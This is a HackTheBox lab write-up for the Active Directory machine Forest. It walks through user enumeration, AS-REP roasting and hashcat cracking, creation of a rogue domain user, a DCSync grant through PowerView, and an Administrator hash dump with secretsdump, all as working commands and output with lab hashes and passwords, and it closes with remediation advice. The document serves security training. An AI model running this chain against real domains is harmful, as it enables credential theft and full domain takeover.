# Forest — HackTheBox Writeup

Platform: HackTheBox | Difficulty: Easy | Target IP: 10.129.95.210 | Attacker IP: 10.10.15.130

## Machine info

![Machine info](images/01-machine-card.png)

## Summary

Forest is a HackTheBox machine built around a Kerberos pre-authentication weakness on an Active Directory service account. The account's password is recovered through an offline attack, providing an initial foothold that a chain of nested group memberships extends into control over a privileged Exchange group. A WriteDacl right left on the domain object by that group allows direct privilege escalation to a full domain compromise via DCSync.

Attack chain: AS-REP Roasting svc-alfresco → BloodHound privilege path → Exchange Windows Permissions membership → DCSync via WriteDacl → Administrator

## 1. Reconnaissance

Reconnaissance began with a TCP port scan.

```
nmap -sS -sV -sC -oN scan.txt 10.129.95.210

PORT     STATE SERVICE      VERSION
53/tcp   open  domain       Simple DNS Plus
88/tcp   open  kerberos-sec Microsoft Windows Kerberos (server time: 2026-12-10 10:37:48Z)
135/tcp  open  msrpc        Microsoft Windows RPC
139/tcp  open  netbios-ssn  Microsoft Windows netbios-ssn
389/tcp  open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds (workgroup: HTB)
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http   Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: FOREST; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: required
|_clock-skew: mean: 2h46m14s, deviation: 4h37m10s, median: 6m13s
| smb-os-discovery: 
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   Computer name: FOREST
|   NetBIOS computer name: FOREST\x00
|   Domain name: htb.local
|   Forest name: htb.local
|   FQDN: FOREST.htb.local
|_  System time: 2026-12-10T02:37:57-08:00
| smb2-time: 
|   date: 2026-12-10T10:37:54
|_  start_date: 2026-12-09T19:55:45
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required
```

The open ports identified the target as an Active Directory domain controller for htb.local, named FOREST, running Windows Server 2016, with SMB signing enabled and required.

## 2. AS-REP Roasting via RPC Enumeration — Cracking svc-alfresco's Hash

SMB accepted a null session, so rpcclient was used to enumerate the full list of domain users.

```
rpcclient -U '' 10.129.95.210 -N
rpcclient $> enumdomusers
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[DefaultAccount] rid:[0x1f7]
user:[$331000-VK4ADACQNUCA] rid:[0x463]
user:[SM_2c8eef0a09b545acb] rid:[0x464]
user:[SM_ca8c2ed5bdab4dc9b] rid:[0x465]
user:[SM_75a538d3025e4db9a] rid:[0x466]
user:[SM_681f53d4942840e18] rid:[0x467]
user:[SM_1b41c9286325456bb] rid:[0x468]
user:[SM_9b69f1b9d2cc45549] rid:[0x469]
user:[SM_7c96b981967141ebb] rid:[0x46a]
user:[SM_c75ee099d0a64c91b] rid:[0x46b]
user:[SM_1ffab36a2f5f479cb] rid:[0x46c]
user:[HealthMailboxc3d7722] rid:[0x46e]
user:[HealthMailboxfc9daad] rid:[0x46f]
user:[HealthMailboxc0a90c9] rid:[0x470]
user:[HealthMailbox670628e] rid:[0x471]
user:[HealthMailbox968e74d] rid:[0x472]
user:[HealthMailbox6ded678] rid:[0x473]
user:[HealthMailbox83d6781] rid:[0x474]
user:[HealthMailboxfd87238] rid:[0x475]
user:[HealthMailboxb01ac64] rid:[0x476]
user:[HealthMailbox7108a4e] rid:[0x477]
user:[HealthMailbox0659cc1] rid:[0x478]
user:[sebastien] rid:[0x479]
user:[lucinda] rid:[0x47a]
user:[svc-alfresco] rid:[0x47b]
user:[andy] rid:[0x47e]
user:[mark] rid:[0x47f]
user:[santi] rid:[0x480]
```

Alongside the default accounts and a set of Exchange-related service and health mailbox accounts, six real user accounts stood out: sebastien, lucinda, svc-alfresco, andy, mark and santi.

The enumdomusers output was saved to user.txt and parsed into a clean username list. impacket-GetNPUsers was then run against it to search for accounts with Kerberos pre-authentication disabled:

```
cat user.txt | awk '{print $1}' | sed 's/user://' | tr -d '[]' > users.txt
```

```
cat users.txt
Administrator
Guest
krbtgt
DefaultAccount
$331000-VK4ADACQNUCA
SM_2c8eef0a09b545acb
SM_ca8c2ed5bdab4dc9b
SM_75a538d3025e4db9a
SM_681f53d4942840e18
SM_1b41c9286325456bb
SM_9b69f1b9d2cc45549
SM_7c96b981967141ebb
SM_c75ee099d0a64c91b
SM_1ffab36a2f5f479cb
HealthMailboxc3d7722
HealthMailboxfc9daad
HealthMailboxc0a90c9
HealthMailbox670628e
HealthMailbox968e74d
HealthMailbox6ded678
HealthMailbox83d6781
HealthMailboxfd87238
HealthMailboxb01ac64
HealthMailbox7108a4e
HealthMailbox0659cc1
sebastien
lucinda
svc-alfresco
andy
mark
santi
```

```
impacket-GetNPUsers htb.local/ -usersfile users.txt -no-pass -request -dc-ip 10.129.95.210
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User HealthMailboxc3d7722 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User HealthMailboxfc9daad doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User HealthMailboxc0a90c9 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User HealthMailbox670628e doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User HealthMailbox968e74d doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User HealthMailbox6ded678 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User HealthMailbox83d6781 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User HealthMailboxfd87238 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User HealthMailboxb01ac64 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User HealthMailbox7108a4e doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User HealthMailbox0659cc1 doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User sebastien doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User lucinda doesn't have UF_DONT_REQUIRE_PREAUTH set
$krb5asrep$23$svc-alfresco@HTB.LOCAL:82710b8789dcd1b46e9cb0aa4a68d805$bd8229990cc8b69f19d01c70839169c85be03b07303441a1dff9be15dcb1741c718689ba8dac189f74e9bddff8bcfc2200dfd2a9a2426a20dfa2cba9505891910326294dc35c60586e97f4d7931ef6b2000802e5a4558d2296991b03a03ad4c84c7b1417ab40ab9a8f1a67a156cf10e71b04c0fc9b3a9edf123292c3764d9f7da48193d3edeca1c4c571cf697c7edf715306bac0e473aa33d5cc9d4cda5f27b7685fe4732471e678d135f4470aab58ad2b9326fb11af0ed5617bf4d5d354b1c691645359c50b8d5a47437626e7a3a219224ee1e9d2a0ce0ca593534590f18f1f341a11d6b03f
[-] User andy doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User mark doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User santi doesn't have UF_DONT_REQUIRE_PREAUTH set
```

The only account vulnerable to AS-REP Roasting was svc-alfresco. Its hash was saved to hash.txt. hashcat identified the captured hash format and cracked it against rockyou.txt:

```
hashcat --identify hash.txt
The following hash-mode match the structure of your input hash:

      # | Name                                                       | Category
  ======+============================================================+======================================
  18200 | Kerberos 5, etype 23, AS-REP                               | Network Protocol
```

```
hashcat -a 0 -m 18200 hash.txt /usr/share/wordlists/rockyou.txt 
$krb5asrep$23$svc-alfresco@HTB.LOCAL:82710b8789dcd1b46e9cb0aa4a68d805$bd8229990cc8b69f19d01c70839169c...11d6b03f:s3rvice
```

## 3. Initial Access as svc-alfresco

The cracked credentials authenticated over WinRM:

![Initial shell as svc-alfresco](images/02-evil-winrm-svc-alfresco.png)

![User target file](images/03-user-flag.png)

## 4. BloodHound Enumeration — Exchange Windows Permissions Privilege Escalation

With a foothold as svc-alfresco, BloodHound was used to map the account's effective permissions across the domain. The resulting graph shows a path through three nested groups to Account Operators, which holds GenericAll over the Exchange Windows Permissions group:

![BloodHound GenericAll path](images/04-bloodhound-genericall-path.png)

A new domain user was created and added to that group, abusing the GenericAll right:

```
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> net user pwned pwned_1 /add /domain
The command completed successfully.
```

```
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> net group "Exchange Windows Permissions" pwned /add /domain
The command completed successfully.
```

BloodHound's graph for Exchange Windows Permissions shows a WriteDacl right over the domain object itself, which contains the Users container, which in turn contains the Domain Admins group:

![BloodHound WriteDacl path](images/05-bloodhound-writedacl-domain.png)

PowerView was uploaded to abuse that right directly, granting pwned the DCSync right:

```
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> upload PowerView.ps1
Info: Uploading /home/kaskamilla/HTB/PowerView.ps1 to C:\Users\svc-alfresco\Desktop\PowerView.ps1
Data: 1027036 bytes of 1027036 bytes copied
Info: Upload successful!
```

```
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> Import-Module .\PowerView.ps1
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> $SecPassword = ConvertTo-SecureString 'pwned_1' -AsPlainText -Force
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> $Cred = New-Object System.Management.Automation.PSCredential('htb.local\pwned', $SecPassword)
*Evil-WinRM* PS C:\Users\svc-alfresco\Desktop> Add-DomainObjectAcl -Credential $Cred -TargetIdentity "DC=htb,DC=local" -PrincipalIdentity pwned -Rights DCSync
```

## 5. Privilege Escalation to Administrator

With DCSync granted to pwned, secretsdump was used to pull the domain's NTDS secrets remotely:

```
impacket-secretsdump htb.local/pwned:pwned_1@10.129.95.210
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
htb.local\Administrator:500:aad3b435b51404eeaad3b435b51404ee:32693b11e6aa90eb43d32c72a07ceea6:::
```

The access-denied error shows the local registry method was blocked, so secretsdump fell back to the DRSUAPI method, the one that actually performs the DCSync operation. Only the Administrator hash was needed. It authenticated over WinRM directly:

![Administrator shell via Evil-WinRM](images/06-evil-winrm-administrator.png)

![Root target file](images/07-root-flag.png)

## Root Cause & Remediation

| Issue | Fix |
|---|---|
| svc-alfresco had Kerberos pre-authentication disabled, allowing AS-REP Roasting against a weak password | Enforce Kerberos pre-authentication on all accounts and apply strong, randomly generated passwords to service accounts |
| Nested group membership gave a low-privilege service account an indirect GenericAll right over Exchange Windows Permissions | Audit and flatten group nesting and apply least privilege to built-in groups such as Account Operators |
| Exchange Windows Permissions held a WriteDacl right over the domain object, allowing any member to grant DCSync to any principal | Remove unnecessary WriteDacl rights from service and application groups and monitor ACL changes on the domain object |
| DCSync rights were not restricted to Domain Controllers and Domain Admins | Restrict directory replication rights to the accounts that require them and alert on unauthorized DCSync requests |
